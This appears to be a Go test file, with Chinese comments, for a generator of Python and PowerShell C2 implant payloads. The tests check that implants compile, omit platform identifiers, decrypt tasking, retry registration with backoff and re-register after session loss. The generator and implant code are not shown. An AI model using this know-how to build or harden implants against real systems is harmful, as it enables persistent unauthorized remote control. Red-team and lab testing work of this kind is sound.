package native

import (
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"testing"
)

func TestGeneratePythonPayloadCompiles(t *testing.T) {
	script, err := GeneratePayload("linux", "python", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	for _, banned := range []string{"pojun", "破军", "spa-api-recon"} {
		if strings.Contains(strings.ToLower(script), banned) {
			t.Fatalf("payload 不应包含平台标识 %q", banned)
		}
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.py")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	py, err := exec.LookPath("python")
	if err != nil {
		py, err = exec.LookPath("python3")
	}
	if err != nil {
		t.Skip("python not available")
	}
	if out, err := exec.Command(py, "-m", "py_compile", file).CombinedOutput(); err != nil {
		t.Fatalf("python syntax: %v\n%s", err, out)
	}
}

func TestGeneratePowerShellPayloadParses(t *testing.T) {
	script, err := GeneratePayload("windows", "powershell", PayloadParams{
		BaseURL: "https://203.0.113.10:8443", PathToken: "pt", PayloadToken: "tok", Secret: "sec", PollSeconds: 5,
	})
	if err != nil {
		t.Fatal(err)
	}
	dir := t.TempDir()
	file := filepath.Join(dir, "implant.ps1")
	if err := os.WriteFile(file, []byte(script), 0o600); err != nil {
		t.Fatal(err)
	}
	pwsh, err := exec.LookPath("pwsh")
	if err != nil {
		t.Skip("pwsh not available")
	}
	check := `$e=$null; [void][System.Management.Automation.Language.Parser]::ParseFile('` + strings.ReplaceAll(file, `'`, `''`) + `',[ref]$null,[ref]$e); if($e.Count){$e|%{$_.Message}; exit 1}`
	if out, err := exec.Command(pwsh, "-NoProfile", "-Command", check).CombinedOutput(); err != nil {
		t.Fatalf("powershell parse: %v\n%s", err, out)
	}
}

// 回归：poll 响应是 {data: <sealed>}，脚本必须解密后再取 tasks；PowerShell
// 变量名大小写不敏感，响应变量不能叫 $poll（会覆盖 $POLL 间隔）。
func TestPayloadsDecryptPollResponse(t *testing.T) {
	py, _ := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(py, `open_env(resp["data"])`) {
		t.Fatal("python implant does not open the poll envelope")
	}
	ps, _ := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if !strings.Contains(ps, "OpenEnv $resp.data") || strings.Contains(ps, "$poll = Send") {
		t.Fatal("powershell implant must decrypt poll data without shadowing $POLL")
	}
}

// 回归：容器/非交互 shell 里 USER/USERNAME 常为空，username 必须回落到 getpass，
// 否则会话列表整列显示空用户名（本地靶场实测）。
func TestPythonPayloadUsernameFallsBackToGetpass(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "getpass.getuser") || !strings.Contains(py, `"username": whoami()`) {
		t.Fatal("python implant must fall back to getpass for username")
	}
}

// 回归：首次注册遇到网络抖动/监听器重启窗口时不能直接退出（本地容器实测：
// 服务重启后 host.docker.internal 短暂不可达，脚本 register 抛 URLError 即死）。
// 两种模板都必须带指数退避的注册重试，时间戳/签名每次重算。
func TestPayloadsRetryInitialRegister(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def register_forever") || !strings.Contains(py, "SID = register_forever()") {
		t.Fatal("python implant must retry initial registration")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Register-Implant") || !strings.Contains(ps, "while (-not $script:SID)") {
		t.Fatal("powershell implant must retry initial registration")
	}
}

// 回归：服务端重启会丢掉内存会话密钥，旧 SID 之后一律 401；植入体必须重新注册，
// 否则会话在 UI 里掉线、脚本却还活着空转，任务永远下发不到。
func TestPayloadsReRegisterAfterSessionLost(t *testing.T) {
	py, err := GeneratePayload("linux", "python", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(py, "def establish") || !strings.Contains(py, `getattr(e, "code", None) == 401`) {
		t.Fatal("python implant must re-register on 401")
	}
	ps, err := GeneratePayload("windows", "powershell", PayloadParams{BaseURL: "https://x", PathToken: "p", PayloadToken: "t", Secret: "s"})
	if err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(ps, "function Establish") || !strings.Contains(ps, "$code -eq 401") {
		t.Fatal("powershell implant must re-register on 401")
	}
}
